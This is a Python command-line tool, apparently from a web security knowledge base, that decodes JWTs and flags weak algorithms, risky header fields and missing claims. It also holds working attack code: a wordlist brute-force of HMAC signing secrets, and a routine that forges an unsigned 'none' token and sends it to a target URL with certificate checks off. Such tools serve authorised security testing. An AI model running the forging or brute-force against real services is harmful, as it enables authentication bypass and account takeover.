#!/usr/bin/env python3
"""
JWT Token Analyzer

Description:
    Decodes a JWT token, analyzes its header and payload for common
    weaknesses: 'none' algorithm acceptance, weak HMAC secrets via
    wordlist bruteforce, expired tokens, missing standard claims,
    and algorithm confusion indicators.

Usage:
    python jwt-analyzer.py -t "eyJhbGciOiJIUzI1NiIs..."
    python jwt-analyzer.py -t "eyJ..." --wordlist secrets.txt
    python jwt-analyzer.py -t "eyJ..." --check-none --url https://target.com/api

Related KB Article:
    webapp-kb/10-api-security/jwt-attacks.md
"""

import argparse
import base64
import hashlib
import hmac
import json
import sys
import time
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def b64url_decode(data):
    """Decode base64url-encoded data with padding correction.

    Args:
        data: Base64url-encoded string

    Returns:
        Decoded bytes
    """
    padding = 4 - len(data) % 4
    if padding != 4:
        data += "=" * padding
    return base64.urlsafe_b64decode(data)


def b64url_encode(data):
    """Encode bytes to base64url without padding.

    Args:
        data: Bytes to encode

    Returns:
        Base64url-encoded string
    """
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def decode_jwt(token):
    """Decode a JWT into its three components.

    Args:
        token: JWT string

    Returns:
        Tuple of (header_dict, payload_dict, signature_bytes, raw_parts)
    """
    parts = token.strip().split(".")
    if len(parts) != 3:
        print("[!] Invalid JWT format (expected 3 parts, got %d)" % len(parts),
              file=sys.stderr)
        sys.exit(1)

    try:
        header = json.loads(b64url_decode(parts[0]))
    except (json.JSONDecodeError, Exception) as e:
        print("[!] Failed to decode header: %s" % e, file=sys.stderr)
        sys.exit(1)

    try:
        payload = json.loads(b64url_decode(parts[1]))
    except (json.JSONDecodeError, Exception) as e:
        print("[!] Failed to decode payload: %s" % e, file=sys.stderr)
        sys.exit(1)

    signature = b64url_decode(parts[2])
    return header, payload, signature, parts


def analyze_header(header):
    """Analyze JWT header for weaknesses.

    Args:
        header: Decoded header dict

    Returns:
        List of finding strings
    """
    findings = []
    alg = header.get("alg", "")

    if alg.lower() == "none":
        findings.append("[CRITICAL] Algorithm is 'none' - token is unsigned!")
    elif alg in ("HS256", "HS384", "HS512"):
        findings.append("[INFO] Symmetric algorithm (%s) - secret key bruteforce possible" % alg)
    elif alg in ("RS256", "RS384", "RS512"):
        findings.append("[INFO] RSA algorithm (%s) - check for algorithm confusion (RS->HS)" % alg)
    elif alg in ("ES256", "ES384", "ES512"):
        findings.append("[INFO] ECDSA algorithm (%s)" % alg)
    elif alg == "":
        findings.append("[CRITICAL] No algorithm specified in header")

    if "jku" in header:
        findings.append("[WARN] JKU header present (%s) - possible JWKS injection" % header["jku"])
    if "x5u" in header:
        findings.append("[WARN] X5U header present - possible certificate injection")
    if "kid" in header:
        findings.append("[INFO] KID present (%s) - test for SQL injection / path traversal" % header["kid"])
    if "jwk" in header:
        findings.append("[WARN] Embedded JWK in header - possible key injection")

    return findings


def analyze_payload(payload):
    """Analyze JWT payload for weaknesses.

    Args:
        payload: Decoded payload dict

    Returns:
        List of finding strings
    """
    findings = []
    now = int(time.time())

    # Check expiration
    exp = payload.get("exp")
    if exp is None:
        findings.append("[WARN] No 'exp' claim - token never expires")
    elif isinstance(exp, (int, float)):
        if exp < now:
            findings.append("[INFO] Token is EXPIRED (exp: %d, now: %d, expired %ds ago)" % (
                exp, now, now - exp
            ))
        else:
            findings.append("[OK] Token expires in %d seconds" % (exp - now))

    # Check issued at
    iat = payload.get("iat")
    if iat is None:
        findings.append("[WARN] No 'iat' claim")
    elif isinstance(iat, (int, float)) and (now - iat) > 86400 * 30:
        findings.append("[WARN] Token issued over 30 days ago")

    # Check not before
    nbf = payload.get("nbf")
    if nbf and isinstance(nbf, (int, float)) and nbf > now:
        findings.append("[INFO] Token not valid yet (nbf: %d)" % nbf)

    # Check standard claims
    for claim in ["iss", "sub", "aud"]:
        if claim not in payload:
            findings.append("[WARN] Missing '%s' claim" % claim)

    # Check for sensitive data in payload
    sensitive_keys = ["password", "secret", "key", "token", "ssn", "credit"]
    for key in payload:
        if any(s in key.lower() for s in sensitive_keys):
            findings.append("[WARN] Potentially sensitive claim: '%s'" % key)

    # Check for admin/role escalation opportunities
    if "role" in payload or "roles" in payload or "admin" in payload:
        role_val = payload.get("role", payload.get("roles", payload.get("admin")))
        findings.append("[INFO] Role claim found: %s = %s" % (
            "role/roles/admin", role_val
        ))

    return findings


def bruteforce_hmac(token, parts, alg, wordlist_path):
    """Attempt to bruteforce the HMAC secret using a wordlist.

    Args:
        token: Original JWT string
        parts: Split JWT parts
        alg: Algorithm from header
        wordlist_path: Path to wordlist file

    Returns:
        Found secret string or None
    """
    alg_map = {"HS256": "sha256", "HS384": "sha384", "HS512": "sha512"}
    hash_alg = alg_map.get(alg)
    if not hash_alg:
        return None

    signing_input = ("%s.%s" % (parts[0], parts[1])).encode("ascii")
    target_sig = b64url_decode(parts[2])

    try:
        with open(wordlist_path, "r", errors="replace") as f:
            for i, line in enumerate(f):
                secret = line.strip()
                if not secret:
                    continue
                computed = hmac.new(
                    secret.encode("utf-8"), signing_input, hash_alg
                ).digest()
                if hmac.compare_digest(computed, target_sig):
                    return secret
                if (i + 1) % 10000 == 0:
                    sys.stderr.write("\r[*] Tried %d secrets..." % (i + 1))
                    sys.stderr.flush()
    except IOError as e:
        print("[!] Cannot read wordlist: %s" % e, file=sys.stderr)

    return None


def test_none_algorithm(token, parts, url):
    """Test if the server accepts a 'none' algorithm token.

    Args:
        token: Original JWT
        parts: Split JWT parts
        url: API endpoint to test against

    Returns:
        Boolean indicating if none algorithm is accepted
    """
    # Forge a token with alg: none
    none_header = b64url_encode(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    none_token = "%s.%s." % (none_header, parts[1])

    try:
        # Test with original token first
        orig_resp = requests.get(url, headers={"Authorization": "Bearer %s" % token},
                                 timeout=10, verify=False)
        # Test with none token
        none_resp = requests.get(url, headers={"Authorization": "Bearer %s" % none_token},
                                 timeout=10, verify=False)

        if none_resp.status_code == orig_resp.status_code and none_resp.status_code < 400:
            return True
    except requests.RequestException as e:
        print("[!] None algorithm test failed: %s" % e, file=sys.stderr)

    return False


def main():
    parser = argparse.ArgumentParser(description="JWT Token Analyzer")
    parser.add_argument("-t", "--token", required=True, help="JWT token to analyze")
    parser.add_argument("--wordlist", default=None,
                        help="Wordlist for HMAC secret bruteforce")
    parser.add_argument("--check-none", action="store_true",
                        help="Test if 'none' algorithm is accepted")
    parser.add_argument("--url", default=None,
                        help="API endpoint for active tests")

    args = parser.parse_args()

    header, payload, signature, parts = decode_jwt(args.token)

    print("=" * 60)
    print("JWT ANALYSIS")
    print("=" * 60)

    print("\n[Header]")
    print(json.dumps(header, indent=2))

    print("\n[Payload]")
    print(json.dumps(payload, indent=2))

    print("\n[Signature]")
    print("  Length: %d bytes" % len(signature))
    print("  Hex:    %s" % signature.hex()[:64])

    print("\n[Header Analysis]")
    for f in analyze_header(header):
        print("  %s" % f)

    print("\n[Payload Analysis]")
    for f in analyze_payload(payload):
        print("  %s" % f)

    # Bruteforce HMAC
    if args.wordlist and header.get("alg", "").startswith("HS"):
        print("\n[HMAC Bruteforce]")
        secret = bruteforce_hmac(args.token, parts, header["alg"], args.wordlist)
        if secret:
            print("\n  [CRITICAL] Secret found: %s" % secret)
        else:
            print("\n  [-] Secret not found in wordlist")

    # Test none algorithm
    if args.check_none and args.url:
        print("\n[None Algorithm Test]")
        if test_none_algorithm(args.token, parts, args.url):
            print("  [CRITICAL] Server accepts 'none' algorithm!")
        else:
            print("  [OK] Server rejects 'none' algorithm")


if __name__ == "__main__":
    main()
